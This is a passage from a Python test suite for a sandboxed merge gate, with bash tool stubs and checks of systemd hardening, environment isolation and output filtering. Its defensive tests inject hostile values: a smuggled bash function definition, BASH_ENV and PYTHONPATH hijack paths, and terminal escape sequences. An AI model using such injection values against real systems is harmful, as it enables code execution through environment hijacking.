    -p) case "$2" in Environment=*) envs+=("${2#Environment=}") ;; WorkingDirectory=*) wd=${2#WorkingDirectory=} ;; esac
        shift 2 ;;
    -*) shift ;;
    *) break ;;
  esac
done
# The test's run directories are below a long temporary path; no step here opens a socket in TMPDIR.
cd "$wd" || exit 1
quiet=0
grep -qx -- --quiet "$SYSTEMD_RUN_ARGV" && quiet=1
[ $quiet = 1 ] || echo "Running as unit: stub.service" >&2
env -i "${envs[@]}" MERGE_GATE_TMPDIR_MAX=4096 "$@"; rc=$?
# The manager's summary after the unit ended, as systemd-run 256 and later prints it without --quiet.
if [ $quiet = 0 ]; then
  echo "Finished with result: ${STUB_RESULT:-$([ $rc = 0 ] && echo success || echo exit-code)}" >&2
  [ -z "${STUB_MEMORY_PEAK-1.5G}" ] || echo "Memory peak: ${STUB_MEMORY_PEAK-1.5G} (swap: 0B)" >&2
  [ -z "${STUB_RUNTIME-}" ] || echo "Service runtime: $STUB_RUNTIME" >&2
  [ -z "${STUB_CPU_TIME-1min 2.500s}" ] || echo "CPU time consumed: ${STUB_CPU_TIME-1min 2.500s}" >&2
fi
exit "${STUB_EXIT:-$rc}"
"""
GITLEAKS_STUB = """\
#!/usr/bin/env bash
# Stub gitleaks on the gate's PATH: records its argv; fails when the test says so.
T=$(dirname "$(dirname "$(dirname "$(dirname "$HOME")")")")
printf '%s\\n' "$@" > "$T/gitleaks.argv"
[ ! -e "$T/gitleaks.finds" ]
"""
GETENT_STUB = """\
#!/usr/bin/env bash
# Stub getent: the configured homelab host resolves to documentation addresses (twice, as getent ahosts does).
if [ "$1" = ahosts ]; then
  [ -e "$GETENT_FAIL" ] && exit 2
  [ "$2" = git.doku-lab.net ] || exit 2
  printf '192.0.2.31      STREAM %s\\n192.0.2.31      DGRAM\\n2001:db8::31    STREAM\\n' "$2"
  exit 0
fi
# The gate's group and the accounts: as a host where only the lead and the gate account are in the group, unless the
# test says otherwise (a real group of the test's user may have other members or be someone's primary group).
if [ "$1" = group ] && [ $# -eq 2 ]; then
  [ -e "$GETENT_GROUP" ] && { cat "$GETENT_GROUP"; exit 0; }
  printf '%s:\\n' "$(/usr/bin/getent group "$2" | cut -d: -f1-3)"
  exit 0
fi
# The gate account's own entry: none when the test says so, else its home is the one the test gives.
if [ "$1" = passwd ] && [ $# -eq 2 ] && [ "$2" = "$(id -un)" ]; then
  [ -e "$GETENT_NOUSER" ] && exit 2
  [ -e "$GETENT_HOME" ] && { printf '%s:x:%s:%s::%s:/usr/sbin/nologin\n' "$2" "$(id -u)" "$(id -g)" "$(cat "$GETENT_HOME")"; exit 0; }
fi
if [ "$1" = passwd ] && [ $# -eq 1 ]; then
  /usr/bin/getent passwd "$(id -un)"
  [ -e "$GETENT_PASSWD" ] && cat "$GETENT_PASSWD"
  exit 0
fi
exec /usr/bin/getent "$@"
"""
# A global address (scope 00), a link-local one and loopback: only the first is this host's global IPv6 address.
IF_INET6 = ("20010db8000000000000000000000099 02 40 00 80 eth0\n"
            "fe800000000000000000000000000001 02 40 20 80 eth0\n"
            "00000000000000000000000000000001 01 80 10 80 lo\n")
FINDMNT_STUB = """\
#!/usr/bin/env bash
# Stub findmnt: the host's /dev/shm (PID 1's view) is mounted nosuid unless the test says otherwise; any other
# question is a failure.
[ "$*" = "--task 1 -n -o OPTIONS --target /dev/shm" ] || { echo "findmnt stub: unexpected arguments: $*" >&2; exit 64; }
[ -e "$FINDMNT_SUID" ] && { echo rw,nodev,relatime; exit 0; }
echo rw,nosuid,nodev,inode64
"""
STAT_STUB = """\
#!/usr/bin/env bash
# Stub stat: with SUDO_LOCKED (see the sudo stub), a closed run directory shows the mode it has on the host (0700:
# the gate account's alone), not the 000 that models it here; anything else as the real stat says. Below the setgid
# runs directory GNU's install keeps the setgid bit and GNU's chmod 000 leaves it (the model reads 2000, the host
# 2700: CI's image); uutils clears it (0 and 700: the workstation). Both are mapped.
[ -n "${SUDO_LOCKED:-}" ] && [ -f "$SUDO_LOCKED" ] || exec /usr/bin/stat "$@"
out=$(/usr/bin/stat "$@") || exit $?
last=${!#}
if grep -qxF -- "$last" "$SUDO_LOCKED"; then out=${out/:0:/:700:}; out=${out/:2000:/:2700:}; fi
printf '%s\n' "$out"
"""
ID_STUB = """\
#!/usr/bin/env bash
# Stub id: uid 0 when the test says so (lead-integrate.sh must refuse to run as root); the real id otherwise.
[ "$1" = -u ] && [ -e "$ID_ROOT" ] && { echo 0; exit 0; }
exec /usr/bin/id "$@"
"""
SYSTEMCTL_STUB = """\
#!/usr/bin/env bash
# Stub systemctl: the service manager's version (the workstation's 259 unless the test says; "unreadable": an error);
# a unit's cgroup (STUB_CGROUP, in the fake tree LEAD_INTEGRATE_CGROUP_ROOT); the merge-gate-* units loaded now (the
# lines of STUB_UNITS) and their stop (recorded in STUB_STOPPED, the unit then no longer listed). TASK-118.
case "$*" in
  "show -p Version --value")
    [ "${SYSTEMD_VERSION:-259}" = unreadable ] && exit 1
    echo "${SYSTEMD_VERSION:-259}.9-1ubuntu1" ;;
  "show -p ControlGroup --value -- merge-gate-"*) [ -z "${STUB_CGROUP:-}" ] || echo "$STUB_CGROUP" ;;
  "list-units --all --plain --no-legend --type=service merge-gate-*")
    [ ! -e "${STUB_LIST_FAIL:-/nonexistent}" ] || { echo "Failed to list units: Connection timed out" >&2; exit 1; }
    [ ! -e "${STUB_UNITS:-/nonexistent}" ] || cat "$STUB_UNITS" ;;
  "stop -- merge-gate-"*)
    echo "$3" >> "${STUB_STOPPED:-/dev/null}"
    [ -z "${STUB_RELEASE:-}" ] || : > "$STUB_RELEASE"
    [ ! -e "${STUB_UNITS:-/nonexistent}" ] || { grep -v "^$3 " "$STUB_UNITS" > "$STUB_UNITS.new"; mv "$STUB_UNITS.new" "$STUB_UNITS"; } ;;
  *) echo "systemctl stub: unexpected arguments: $*" >&2; exit 64 ;;
esac
"""
PGREP_STUB = """\
#!/usr/bin/env bash
# Stub pgrep: the gate account is idle unless the test says otherwise.
[ -e "$PGREP_BUSY" ] && { echo 4242; exit 0; }
exit 1
"""


# A steps unit under CPUQuota=500% that its quota held back in 40 of 100 periods, 157 processes at its peak.
FAKE_UNIT_CGROUP = {"cpu.stat": "usage_usec 62500000\nuser_usec 50000000\nsystem_usec 12500000\nnr_periods 100\n"
                                "nr_throttled 40\nthrottled_usec 45000000\nnr_bursts 0\nburst_usec 0\n",
                    "pids.peak": "157\n", "memory.peak": "1610612736\n", "cpu.max": "500000 100000\n"}


def fake_gate_files(gate_id):
    """The stub gate beside the real parser: lead-integrate.sh runs main's parser itself for the patch checks."""
    return {"scripts/merge-gate.sh": FAKE_GATE.format(gate_id=gate_id), "scripts/merge-gate-steps.py": STEPS.read_text()}


def setup_integration(tmp: Path, files: dict):
    """A remote, the lead's checkout of it (hook installed), the gate tree and the stubs."""
    env = toy_env(tmp)
    stubs = tmp / "stubs"
    stubs.mkdir()
    for name, text in (("sudo", SUDO_STUB), ("pgrep", PGREP_STUB), ("systemd-run", SYSTEMD_RUN_STUB), ("getent", GETENT_STUB),
                       ("findmnt", FINDMNT_STUB), ("stat", STAT_STUB), ("id", ID_STUB), ("systemctl", SYSTEMCTL_STUB)):
        (stubs / name).write_text(text)
        (stubs / name).chmod(0o755)
    group = grp.getgrgid(os.getgid()).gr_name
    gate_root = tmp / "merge-gate"
    gate_root.mkdir()
    gate_root.chmod(0o2750)
    (tmp / "stray").mkdir()
    (tmp / "shm").mkdir()  # the units' write set as the gate's searches see it (the host's /tmp, /var/tmp, /dev/shm)
    gate_bin = tmp / "gate-bin"
    gate_bin.mkdir()
    (gate_bin / "gitleaks").write_text(GITLEAKS_STUB)
    (gate_bin / "gitleaks").chmod(0o755)
    # What the worktree release's process scan reads about /proc (#831): a /proc that shows every process, wherever the
    # tests run (the gate's unit mounts /proc with hidepid=invisible); check_integration_worktree_lifecycle hides them.
    (tmp / "mountinfo.visible").write_text(MOUNTINFO_VISIBLE)
    env.update(LEAD_WORKTREES_MOUNTINFO=str(tmp / "mountinfo.visible"), LEAD_WORKTREES_PIDNS=INITIAL_PIDNS)
    env.update(PATH=f"{stubs}:{env['PATH']}", MERGE_GATE_PATH=f"{gate_bin}:/usr/bin:/bin", SUDO_LOG=str(tmp / "sudo.log"), PGREP_BUSY=str(tmp / "pgrep.busy"), FINDMNT_SUID=str(tmp / "findmnt.suid"), GETENT_GROUP=str(tmp / "getent.group"), GETENT_PASSWD=str(tmp / "getent.passwd"), GETENT_FAIL=str(tmp / "getent.fail"), GETENT_NOUSER=str(tmp / "getent.nouser"), ID_ROOT=str(tmp / "id.root"), MERGE_GATE_SYSTEMCTL=str(stubs / "systemctl"), GETENT_HOME=str(tmp / "getent.home"),
               SYSTEMD_RUN_ARGV=str(tmp / "systemd-run.argv"), MERGE_GATE_USER=getpass.getuser(),
               MERGE_GATE_GROUP=group, MERGE_GATE_ROOT=str(gate_root), MERGE_GATE_TOOLS="none",
               MERGE_GATE_STRAY_ROOTS=str(tmp / "stray"), MERGE_GATE_STRAY_PRUNE="", MERGE_GATE_WRITE_SET=str(tmp / "shm"), MERGE_GATE_PUBLIC_IPV4="198.51.100.7",
               MERGE_GATE_IF_INET6=str(tmp / "if_inet6"),
               # The units' cgroup as the lead reads it while they run (TASK-118): a fake tree, read every second.
               STUB_CGROUP="/system.slice/stub.service", LEAD_INTEGRATE_CGROUP_ROOT=str(tmp / "cgroup"),
               LEAD_INTEGRATE_SAMPLE_SECONDS="1", STUB_UNITS=str(tmp / "units.loaded"), STUB_STOPPED=str(tmp / "units.stopped"))
    (tmp / "if_inet6").write_text(IF_INET6)
    write_files(tmp / "cgroup/system.slice/stub.service", FAKE_UNIT_CGROUP)
    # The gate account's home in the password database: a plain directory of the test's (the real one is the role's).
    (tmp / "gate-home").mkdir()
    (tmp / "getent.home").write_text(str(tmp / "gate-home"))
    (tmp / "gate.calls").write_text("")
    origin = tmp / "origin.git"
    git(tmp, env, "init", "-q", "--bare", str(origin))
    seed = tmp / "seed"
    write_files(seed, TOY_HARNESS | toy_workflow_files(tmp / "marks") | files)
    (seed / ".gitleaksignore").write_text("main-ignore-entry\n")
    (seed / ".githooks").mkdir(parents=True, exist_ok=True)
    shutil.copy(HOOK, seed / ".githooks/pre-push")
    write_files(seed, {".gitignore": ".local/\n.venv/\n", "shared.txt": "one\n", "docs/home.md": "home\n"})
    (seed / "docs/hubs").mkdir(parents=True, exist_ok=True)
    (seed / "docs/hubs/link.md").symlink_to("../home.md")
    git(seed, env, "init", "-q")
    commit_all(seed, env, "toy: base")
    git(seed, env, "push", "-q", str(origin), "main")
    lead = tmp / "lead"
    git(tmp, env, "clone", "-q", str(origin), str(lead))
    run(["bash", str(INSTALL_HOOKS)], lead, env)
    return env, origin, lead


def toy_workflow_files(marks, breaks="third", body='echo third >> "$MARKS/order"'):
    return {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks=breaks, body=body),
            ".forgejo/workflows/harness-docs-validate.yml": TOY_DOCS.format(marks=marks)}


def worker_branch(lead, env, name, files, base="origin/main", remove=()):
    git(lead, env, "checkout", "-q", "-b", name, base)
    write_files(lead, files)
    for path in remove:
        git(lead, env, "rm", "-q", "-r", path)
    sha = commit_all(lead, env, f"feat: {name}")
    git(lead, env, "checkout", "-q", "main")
    return sha


def gate_calls(tmp):
    """[(gate id, user, git dir, ref, code dir, harness mark)] of the stub gates, in order."""
    return [tuple(line.split()) for line in (tmp / "gate.calls").read_text().splitlines()]


def integrate(lead, env, *args):
    # Input on stdin: a unit that inherited it could read it (the stub systemd-run records that).
    result = run(["bash", str(INTEGRATE), *args], lead, env, check=False, stdin="lead-input\n")
    return result.returncode, result.stdout + result.stderr


def drop_worktrees(lead, env):
    for line in git(lead, env, "worktree", "list", "--porcelain").splitlines()[1:]:
        if line.startswith("worktree "):
            git(lead, env, "worktree", "remove", "--force", line.split(" ", 1)[1])


def drop_runs(tmp):
    for kept in (tmp / "merge-gate/runs").iterdir():
        shutil.rmtree(kept)


def expected_unit_argv(env, run_dir, code_dir, base, sha, mode, home, no_pid_namespace=False):
    """The exact systemd-run command line lead-integrate.sh must use (what sudo -n is given). `home`: the account's
    home of the password database the run's home is mounted over (where `echo ~user` points), or None: no mount."""
    user, group = env["MERGE_GATE_USER"], env["MERGE_GATE_GROUP"]
    home_bind = ["-p", f"BindPaths={run_dir}/home:{home}"] if home else []
    return ["--wait", "--pipe", "--collect", "--expand-environment=no", None,  # --unit=<varies>
            "-p", f"User={user}", "-p", f"Group={group}",
            "-p", "PrivateTmp=yes", "-p", "PrivateDevices=yes", "-p", "NoNewPrivileges=yes",
            # Only the checks unit refuses set-id bits: the steps build the relay's setgid directories.
            *(["-p", "RestrictSUIDSGID=yes"] if mode == "checks" else []),
            "-p", "RemoveIPC=yes",
            # The account's user and persistent keyrings outlive the units: neither unit reaches them (TASK-124).
            "-p", "SystemCallFilter=~add_key keyctl request_key", "-p", "SystemCallErrorNumber=EPERM",
            "-p", "ProtectSystem=strict", "-p", "ProtectHome=yes",
            "-p", "ProtectProc=invisible", "-p", "ProcSubset=pid", *([] if no_pid_namespace else ["-p", "PrivatePIDs=yes"]),
            *[a for path in M.GATE_NETWORK["inaccessible"] for a in ("-p", f"InaccessiblePaths={path}")],
            *(["-p", "PrivateNetwork=yes", "-p", "RestrictAddressFamilies=AF_UNIX"] if mode == "checks" else
              ["-p", f"IPAddressDeny={' '.join(M.GATE_NETWORK['deny'])} 2001:db8::99/128 198.51.100.7/32",
               "-p", "IPAddressAllow=192.0.2.31/32 2001:db8::31/128",
               "-p", "RestrictAddressFamilies=AF_UNIX AF_INET AF_INET6 AF_NETLINK",
               "-p", f"BindReadOnlyPaths={code_dir}/net/resolv.conf:/etc/resolv.conf",
               "-p", f"BindReadOnlyPaths={code_dir}/net/hosts:/etc/hosts",
               "-p", f"Environment={M.NO_LOOPBACK_ENV}=1"]),
            "-p", f"ReadWritePaths={run_dir}", *home_bind,
            "-p", "KillMode=control-group", "-p", "RuntimeMaxSec=2h", "-p", "MemoryMax=5G",
            # The steps unit is throttled before its cap: the machine is shared (TASK-112 review round 1).
            *(["-p", "MemoryHigh=4G"] if mode == "steps" else []),
            # An OOM kill stops the whole unit (it fails), whatever the manager's DefaultOOMPolicy= (TASK-124 review).
            "-p", "OOMPolicy=stop", "-p", "TasksMax=4096",
            "-p", "UMask=0077", "-p", f"WorkingDirectory={run_dir}",
            "-p", f"Environment=PATH={env['MERGE_GATE_PATH']}", "-p", f"Environment=HOME={run_dir}/home",
            "-p", "Environment=LANG=C.UTF-8",
            "-p", f"Environment=TMPDIR={run_dir}", "-p", f"Environment=MERGE_GATE_TMPDIR={run_dir}",
            "-p", f"Environment=MERGE_GATE_MODE={mode}",
            "-p", f"Environment=MERGE_GATE_PYTHON={env['MERGE_GATE_PYTHON']}",
            "-p", f"Environment=MERGE_GATE_TOOLS={env['MERGE_GATE_TOOLS']}",
            "-p", f"Environment=MERGE_GATE_HARNESS={code_dir}/agent-harness", "-p", f"Environment=MERGE_GATE_PLAN={code_dir}/plan",
            "-p", f"Environment=MERGE_GATE_GITLEAKSIGNORE={code_dir}/gitleaksignore",
            "-p", f"Environment=MERGE_GATE_BASE={base}", "-p", "Environment=MERGE_GATE_TAIL=200",
            # The unit's stderr into its stdout before the gate runs: systemd-run's own stderr (its summary of the
            # unit, with the memory peak) stays the manager's.
            "/bin/bash", "--noprofile", "--norc", "-c", 'exec 2>&1; exec /bin/bash --noprofile --norc "$@"', "merge-gate",
            f"{code_dir}/merge-gate.sh",
            str(Path(env["MERGE_GATE_ROOT"]) / "candidates.git"), sha]


def check_unit_argv(tmp, env, base, home="default", no_pid_namespace=False):
    """Both units (trusted checks, then steps): exact argv, distinct 0700 run directories, stdin not the caller's."""
    home = tmp / "gate-home" if home == "default" else home
    run_dirs = []
    for mode in ("checks", "steps"):
        argv = (tmp / f"systemd-run.argv.{mode}").read_text().splitlines()
        run_dir = next(a.split("=", 1)[1] for a in argv if a.startswith("ReadWritePaths="))
        code_dir = str(Path(argv[-3]).parent)
        assert Path(run_dir).parent == tmp / "merge-gate/runs" and Path(code_dir).parent == tmp / "merge-gate", argv
        assert re.fullmatch(rf"run\.[0-9a-f]{{12}}\.{mode[0]}[tmc]\.[0-9]{{6}}\.[0-9]+", Path(run_dir).name), run_dir
        expected = expected_unit_argv(env, run_dir, code_dir, base, argv[-1], mode, home, no_pid_namespace)
        assert argv[4].startswith("--unit=merge-gate-") and f"-{mode}-" in argv[4], argv[4]
        assert argv[:4] + argv[5:] == expected[:4] + expected[5:], \
            "\n".join(f"{a!r} != {b!r}" for a, b in zip(argv, expected) if a != b) or (argv, expected)
        run_dirs.append(run_dir)
    sudo = (tmp / "sudo.log").read_text().splitlines()
    assert any(line.startswith("-n systemd-run --wait --pipe --collect ") for line in sudo), sudo
    assert not any("pkill" in line for line in sudo), "the unit's cgroup is killed, never pkill"
    assert not (tmp / "systemd-run.argv.stdin").exists(), (tmp / "systemd-run.argv.stdin").read_text()
    for run_dir in run_dirs:
        assert f"-n install -d -o {env['MERGE_GATE_USER']} -g {env['MERGE_GATE_GROUP']} -m 0700 -- {run_dir} {run_dir}/home" in sudo, sudo
        # The run directory is the gate account's alone: the lead reads the home's owner and mode as root (a plain
        # stat passed here, where the test user owns everything, and failed on the first real run).
        assert f"-n stat -c %U:%G:%a:%F -- {run_dir}/home" in sudo, sudo
        assert f"-n rm -rf --one-file-system -- {run_dir}" in sudo, "every run directory is removed after its run"
    return run_dirs


def check_integration(tmp: Path):
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    stamps = lead / ".local/merge-gate"
    runs = tmp / "merge-gate/runs"
    marks = tmp / "marks"
    start = git(lead, env, "rev-parse", "main")
    mode = tmp / "fake-gate.mode"

    def origin_main():
        return git(lead, env, "--git-dir", str(origin), "rev-parse", "main")

    def nothing_moved(rc, out, needle):
        assert rc != 0 and needle in out, out
        assert git(lead, env, "rev-parse", "main") == before == origin_main(), out
        drop_worktrees(lead, env)

    def units():
        return len(gate_calls(tmp)), len((tmp / "checks.calls").read_text().splitlines()) \
            if (tmp / "checks.calls").exists() else 0

    # task/one changes the body of a CI step: not a gate change, but shown and stamped.
    worker_branch(lead, env, "task/one", {"feature-1.txt": "one\n"} | toy_workflow_files(marks, body="echo changed"))
    before = start

    # The gate fails: no stamp, main and origin unchanged, the worktree kept, the run directories removed.
    mode.write_text("fail")
    rc, out = integrate(lead, env, "task/one")
    assert rc != 0 and "the main merge gate failed" in out and "worktree kept" in out, out
    assert git(lead, env, "rev-parse", "main") == start and origin_main() == start
    assert not list(stamps.glob("*.ok")), "no stamp without a pass"
    check_unit_argv(tmp, env, start)
    sudo = (tmp / "sudo.log").read_text().splitlines()
    finds = [line for line in sudo if line.startswith(f"-n find {tmp / 'stray'} -mindepth 1 -xdev ( -path {runs} ) -prune -o -user ")]
    write_set = [line for line in sudo if line.startswith(f"-n find {tmp / 'shm'} -mindepth 1 -xdev ( -path {runs} ) -prune -o -user ")]
    # The full search before the first unit; after each of the two units its write set (TASK-118 correction 5); the
    # full search after the last unit only on the way to a stamp (here the gate failed: nothing moves).
    assert (len(finds), len(write_set)) == (1, 2), (finds, write_set)
    calls = gate_calls(tmp)
    assert len(calls) == 1 and calls[0][0] == "main" and calls[0][2] == str(tmp / "merge-gate/candidates.git"), calls
    assert calls[0][5] == "main", "main's harness is shipped with the gate"
    checks = (tmp / "checks.calls").read_text().split()
    assert checks[0] == "main" and checks[2].endswith("/gitleaksignore"), "the trusted checks ran first, with main's ignore file"
    assert "| ==> " not in out
    # The plan the gate ran is the lead's, from main's parser: the candidate's changed step body is in it.
    plan_rows = (tmp / "gate.plan").read_text().splitlines()
    assert any(r.split("\t")[1:3] == ["run", "validate.yml: third"] for r in plan_rows), plan_rows
    script = next(r.split("\t")[3] for r in plan_rows if r.split("\t")[2] == "validate.yml: third")
    assert Path(script).parent.name == "plan" and Path(script).parent.parent.parent == tmp / "merge-gate", script
    assert not [p for p in (tmp / "merge-gate").iterdir() if p.name.startswith("code.")], "copies are removed"
    assert not list(runs.iterdir()), "no run directory outlives its run: no later run can read it"
    drop_worktrees(lead, env)

    # The unit's environment is exactly its Environment= list: nothing of the caller's reaches the gate.
    hostile = dict(env, PYTHONPATH=str(tmp / "evil"), BASH_ENV=str(tmp / "evil.sh"), LD_PRELOAD="",
                   **{"BASH_FUNC_bash%%": "() { echo hijacked; }"})
    integrate(lead, hostile, "task/one")
    for unit_mode in ("checks", "steps"):
        gate_env = dict(line.split("=", 1) for line in (tmp / f"gate.env.{unit_mode}").read_text().splitlines() if "=" in line)
        assert set(gate_env) - {"PWD", "SHLVL", "_", "OLDPWD", "MERGE_GATE_TMPDIR_MAX"} == {  # the last: the stub unit's own
            "PATH", "HOME", "LANG", "TMPDIR", "MERGE_GATE_TMPDIR", "MERGE_GATE_MODE", "MERGE_GATE_PYTHON",
            "MERGE_GATE_TOOLS", "MERGE_GATE_HARNESS", "MERGE_GATE_PLAN", "MERGE_GATE_GITLEAKSIGNORE",
            "MERGE_GATE_BASE", "MERGE_GATE_TAIL"} | ({M.NO_LOOPBACK_ENV} if unit_mode == "steps" else set()), gate_env
        assert gate_env["PATH"] == env["MERGE_GATE_PATH"] and gate_env["HOME"].startswith(str(runs)), gate_env
        assert gate_env["MERGE_GATE_MODE"] == unit_mode
        # The raised socket-path limit is the stub unit's own (the toy paths are long); the real unit never sets it.
        assert gate_env["MERGE_GATE_TMPDIR_MAX"] == "4096", gate_env
        assert not any("MERGE_GATE_TMPDIR_MAX" in a for a in (tmp / f"systemd-run.argv.{unit_mode}").read_text().splitlines())
    drop_worktrees(lead, env)

    # Exit 0 is not enough: the PASS line must name the candidate's sha, tree and the lead's plan.
    for bogus in ("othersha", "othertree", "nopass", "ownplan"):
        mode.write_text(bogus)
        rc, out = integrate(lead, env, "task/one")
        nothing_moved(rc, out, "exited 0 without a PASS line naming")
    assert not list(stamps.glob("*.ok"))
    # The trusted checks fail, or say nothing: the steps never run.
    for bogus, needle in (("checks-fail", "the trusted checks failed"), ("checks-nopass", "without a CHECKS-PASS line")):
        mode.write_text(bogus)
        steps_before = units()[0]
        rc, out = integrate(lead, env, "task/one")
        nothing_moved(rc, out, needle)
        assert units()[0] == steps_before, "no candidate step runs after the trusted checks fail"

    # Escape sequences from the unit reach neither the terminal nor the stamp; a marker line with one is no marker.
    mode.write_text("escape")
    rc, out = integrate(lead, env, "task/one", "--no-push")
    assert rc == 0, out
    assert "\x1b" not in out and "\x07" not in out and "\r" not in out and "evil [2J]0;owned tail" in out, repr(out)
    assert not re.search("[\x80-\x9f]", out) and "c1 [2J  end é" in out, repr(out)  # C1 controls in UTF-8 too, é kept
    sha = git(lead, env, "rev-parse", "main")
    stamp_text = (stamps / f"{sha}.ok").read_text()
    assert not re.search(r"[\x00-\x08\x0b-\x1f\x7f]", stamp_text), repr(stamp_text)
    log_text = "".join(p.read_text() for p in stamps.glob("integrate.*.log"))
    assert "\x1b" not in log_text, "the log holds the filtered output only"
    # Undo it for the rest of the test: main back to the start, the stamp gone.
    git(lead, env, "reset", "-q", "--hard", start)
    (stamps / f"{sha}.ok").unlink()

    # Output past the cap is cut with a marker; a PASS line past it does not count.
    mode.write_text("flood")
    rc, out = integrate(lead, dict(env, MERGE_GATE_OUTPUT_MAX_MIB="1"), "task/one")
    nothing_moved(rc, out, "exited 0 without a PASS line naming")
    assert f"lead-integrate: [unit output cut after {1024 * 1024} bytes]" in out and len(out) < 1500000, len(out)
    mode.write_text("pass")
    # The homelab host the steps need does not resolve: refused before the steps unit.
    (tmp / "getent.fail").write_text("")
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, "cannot resolve git.doku-lab.net")
    (tmp / "getent.fail").unlink()

    # Something still runs as the gate account, or it left a file anywhere: refused before any gate.
    calls_before = units()
    (tmp / "pgrep.busy").write_text("")
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, "are running")
    (tmp / "pgrep.busy").unlink()
    (tmp / "stray/shm-leftover").write_text("setuid shell, say\n")
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, f"files of {env['MERGE_GATE_USER']} exist outside {runs}")
    assert f"  {tmp / 'stray/shm-leftover'}" in out, out
    (tmp / "stray/shm-leftover").unlink()
    # Container storage is left out of the search only while it is root's and closed to every other account: a
    # directory of another owner under such a name is still searched.
    engine = tmp / "stray/engine"
    engine.mkdir(mode=0o700)
    (engine / "layer-file").write_text("x\n")
    rc, out = integrate(lead, dict(env, MERGE_GATE_STRAY_PRUNE=str(engine)), "task/one")
    nothing_moved(rc, out, f"files of {env['MERGE_GATE_USER']} exist outside {runs}")
    assert f"  {engine / 'layer-file'}" in out and "not searched" not in out, out
    # The same directory seen as root:root 0700 (a stat stub for that path only) is left out and named; a file of the
    # account beside it is still found; a name that is a pattern is refused.
    real_stat, stubs = shutil.which("stat", path="/usr/bin:/bin"), Path(env["PATH"].split(":")[0])
    (stubs / "stat").write_text(f'#!/bin/sh\nfor a; do last=$a; done\n[ "$last" = "{engine}" ] && [ "$2" = "%U:%G:%a" ] && '
                                f'{{ echo root:root:700; exit 0; }}\nexec {real_stat} "$@"\n')
    (stubs / "stat").chmod(0o755)
    (tmp / "stray/beside").write_text("x\n")
    rc, out = integrate(lead, dict(env, MERGE_GATE_STRAY_PRUNE=str(engine)), "task/one")
    nothing_moved(rc, out, f"files of {env['MERGE_GATE_USER']} exist outside {runs}")
    assert f"not searched for files of {env['MERGE_GATE_USER']}: {engine}" in out, out
    assert f"  {tmp / 'stray/beside'}" in out and str(engine / "layer-file") not in out, out
    assert f"( -path {runs} -o -path {engine} ) -prune -o -user " in (tmp / "sudo.log").read_text()
    (tmp / "stray/beside").unlink()
    rc, out = integrate(lead, dict(env, MERGE_GATE_STRAY_PRUNE=str(tmp / "stray/*")), "task/one")
    nothing_moved(rc, out, "is not a plain absolute path")
    (stubs / "stat").unlink()
    (engine / "layer-file").unlink()
    engine.rmdir()
    assert units() == calls_before

    # The steps units run without RestrictSUIDSGID= (they build setgid directories): refused when /dev/shm, the one
    # shared place they can write, would honour a set-id file. The checks unit has run by then; nothing moves.
    (tmp / "findmnt.suid").write_text("")
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, "/dev/shm is not mounted nosuid")
    assert units()[0] == calls_before[0] and units()[1] == calls_before[1] + 1, "the checks ran, no steps unit started"
    (tmp / "findmnt.suid").unlink()
    calls_before = units()
    # ... and when anyone but the lead could enter the runs directory: another member of the gate's group, or an
    # account that has it as its primary group.
    gate_group = grp.getgrgid(os.getgid())
    (tmp / "getent.group").write_text(f"{gate_group.gr_name}:x:{gate_group.gr_gid}:{env['MERGE_GATE_USER']},intruder\n")
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, f"group {gate_group.gr_name} has the member intruder")
    (tmp / "getent.group").unlink()
    (tmp / "getent.passwd").write_text(f"sidedoor:x:4242:{gate_group.gr_gid}::/nonexistent:/usr/sbin/nologin\n")
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, "accounts with")
    assert "sidedoor" in out, out
    (tmp / "getent.passwd").unlink()
    assert units()[0] == calls_before[0], "no steps unit started"
    calls_before = units()

    # The gate tree must be the lead's, 2750, and not a link.
    (tmp / "merge-gate").chmod(0o2770)
    rc, out = integrate(lead, env, "task/one")
    assert rc != 0 and "expected" in out and "refusing to run the gate" in out, out
    (tmp / "merge-gate").chmod(0o2750)
    runs.chmod(0o2770)
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, f"{runs} is ")
    runs.chmod(0o2750)
    link = tmp / "merge-gate-link"
    link.symlink_to(tmp / "merge-gate")
    rc, out = integrate(lead, dict(env, MERGE_GATE_ROOT=str(link)), "task/one")
    assert rc != 0 and "symbolic link" in out, out
    drop_worktrees(lead, env)
    # One integration at a time.
    lock = stamps / ".integrate.lock"
    holder = subprocess.Popen(["flock", str(lock), "sleep", "30"], start_new_session=True)
    try:
        for _ in range(50):
            if run(["flock", "-n", str(lock), "true"], tmp, env, check=False).returncode != 0:
                break
            time.sleep(0.1)
        rc, out = integrate(lead, env, "task/one")
        assert rc != 0 and "another lead-integrate.sh is running" in out, out
    finally:
        os.killpg(holder.pid, 9)  # flock and the sleep that inherited the lock
        holder.wait()

    # A leftover run directory (an interrupted run) is removed before the next run; gate refs go after 14 days by
    # the time the lead recorded them, not by any date in the commit.
    leftover = runs / "run.leftover.main.steps.1.1"
    leftover.mkdir()
    (leftover / "secret-of-an-earlier-run").write_text("x\n")
    cand = tmp / "merge-gate/candidates.git"
    git(lead, env, "push", "-q", "--no-verify", str(cand), "origin/main:refs/heads/gate/old")
    git(lead, env, "push", "-q", "--no-verify", str(cand), "origin/main:refs/heads/gate/recent")
    old_env = dict(env, GIT_COMMITTER_DATE="2000-01-01T00:00:00Z", GIT_AUTHOR_DATE="2000-01-01T00:00:00Z")
    git(lead, old_env, "checkout", "-q", "-b", "old-dated", "origin/main")
    git(lead, old_env, "commit", "-q", "--allow-empty", "-m", "an old commit date, recorded just now")
    git(lead, env, "push", "-q", "--no-verify", str(cand), "old-dated:refs/heads/gate/old-dated")
    git(lead, env, "checkout", "-q", "main")
    now = int(time.time())
    with (stamps / "gate-refs.tsv").open("a") as record:
        record.write(f"{now - 15 * 86400}\trefs/heads/gate/old\n{now - 86400}\trefs/heads/gate/recent\n"
                     f"{now}\trefs/heads/gate/old-dated\n")

    # The gate passes, --no-push: stamp, fast-forward to a --no-ff merge, no push.
    mode.write_text("pass")
    rc, out = integrate(lead, env, "task/one", "--message", "merge: task one", "--no-push")
    assert rc == 0, out
    assert not leftover.exists() and f"removed the leftover {leftover}" in out, out
